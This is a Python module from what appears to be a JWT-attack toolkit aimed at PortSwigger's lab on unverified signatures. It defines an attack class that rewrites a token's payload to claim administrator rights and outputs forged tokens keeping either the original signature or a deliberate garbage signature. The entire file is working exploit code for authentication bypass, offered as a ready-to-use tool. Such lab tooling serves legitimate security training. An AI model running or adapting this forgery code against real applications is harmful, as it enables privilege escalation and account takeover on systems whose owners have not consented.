"""A. Signature not verified (PortSwigger Lab 1).

The server decodes the token but never checks the signature. So we keep the
original signature (or garbage) and just rewrite the payload to make us admin.
"""
from __future__ import annotations

from ..jwt_codec import JWT, json_b64, b64url_encode
from .base import Attack, Candidate, Context


class UnverifiedSignature(Attack):
    name = "unverified-signature"
    description = "Rewrite payload, keep/garble signature (server never verifies)."

    def applicable(self, jwt: JWT, ctx: Context) -> bool:
        return True  # always worth a cheap try

    def forge(self, jwt: JWT, ctx: Context) -> list[Candidate]:
        payload = self._payload(jwt, ctx)
        header_b = json_b64(jwt.header)
        payload_b = json_b64(payload)

        out: list[Candidate] = []
        # 1) keep the exact original signature
        out.append(Candidate(
            token=f"{header_b}.{payload_b}.{b64url_encode(jwt.signature)}",
            attack=self.name, note="original signature retained",
        ))
        # 2) obviously invalid signature — proves it is truly unchecked
        out.append(Candidate(
            token=f"{header_b}.{payload_b}.aW52YWxpZA",
            attack=self.name, note="garbage signature",
        ))
        return out
